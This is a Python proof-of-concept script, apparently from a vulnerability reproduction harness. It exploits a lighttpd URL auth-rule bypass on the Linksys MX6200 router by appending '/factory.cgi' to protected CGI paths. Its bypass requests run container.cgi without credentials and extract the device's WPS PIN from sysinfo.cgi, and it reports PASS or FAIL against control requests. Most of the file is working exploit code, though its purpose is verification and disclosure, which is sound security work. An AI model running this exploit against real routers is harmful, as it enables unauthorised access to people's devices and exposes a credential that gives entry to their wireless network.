#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-lt-auth-bypass - lighttpd URL auth rule bypass on Linksys MX6200 1.0.14.216738.

The generated lighttpd config requires auth for every `.cgi` path except those
matched by `(?:factory\\.cgi)|(?:cert\\.cgi)`:

    $HTTP["url"] =~ "(?:fwupdate.html)|(?:\\.cgi)" {
        $HTTP["url"] !~ "(?:factory\\.cgi)|(?:cert\\.cgi)" { auth.require = ... }
    }

Because the exclusion is an unanchored substring match on the whole URL, a
request for `<script>.cgi/factory.cgi` contains "factory.cgi", skips auth, and
lighttpd still resolves `<script>.cgi` as the CGI script (the trailing part is
PATH_INFO).  Any auth-protected .cgi is then reachable without credentials.

Capture: both the HTTPS port and the plain-HTTP port (nonce carrier) are
captured by the caller's filter (http_port = https_port - 1).
"""
import argparse
import re
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://host:port (443 port)")
    ap.add_argument("--http-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "https")
    if scheme != "https":
        sys.stderr.write("this PoC needs the HTTPS port\n")
        return 2
    http_port = args.http_port or (port - 1)
    print(f"target={args.target} host={host} https={port} http={http_port} nonce={nonce()}")

    checks = Checks()

    # plaintext nonce carrier over the HTTP port (JNAP is served on :80 without TLS)
    st, j, _ = jnap(host, http_port, "core/GetDeviceInfo", {})
    checks.add("HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP",
               st == 200 and (j or {}).get("result") == "OK",
               f"HTTP {st} result={(j or {}).get('result')}")

    # control: protected CGI without credentials is rejected
    st1, b1 = http_request(f"https://{host}:{port}/cgi-bin/container.cgi?CMD=LIST")
    checks.add("control: /cgi-bin/container.cgi without credentials -> 401",
               st1 == 401, f"HTTP {st1}")

    # bypass: append /factory.cgi -> auth skipped, container.cgi executed
    st2, b2 = http_request(
        f"https://{host}:{port}/cgi-bin/container.cgi/factory.cgi?CMD=LIST")
    checks.add("bypass: /cgi-bin/container.cgi/factory.cgi runs container.cgi unauthenticated -> 200",
               st2 == 200 and "function Install()" in b2 and "function Remove()" in b2,
               f"HTTP {st2} body[:100]={b2[:100]!r}")

    # control: sysinfo.cgi is auth protected
    st3, _ = http_request(f"https://{host}:{port}/sysinfo.cgi?section=fwinfo")
    checks.add("control: /sysinfo.cgi without credentials -> 401",
               st3 == 401, f"HTTP {st3}")

    # bypass: sysinfo output leaks syscfg incl. the device WPS PIN
    st4, b4 = http_request(f"https://{host}:{port}/sysinfo.cgi/factory.cgi",
                           timeout=90)
    m = re.search(r"device::wps_pin=(\S+)", b4)
    checks.add("bypass: /sysinfo.cgi/factory.cgi -> 200 leaks device::wps_pin",
               st4 == 200 and bool(m),
               f"HTTP {st4} bytes={len(b4)} wps_pin={m.group(1) if m else None}")

    if checks.all_ok:
        finish("PASS",
               "unauth GET /cgi-bin/container.cgi/factory.cgi -> 200 executed container.cgi "
               "and /sysinfo.cgi/factory.cgi -> 200 leaked device::wps_pin; "
               "same scripts without the /factory.cgi suffix returned 401")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
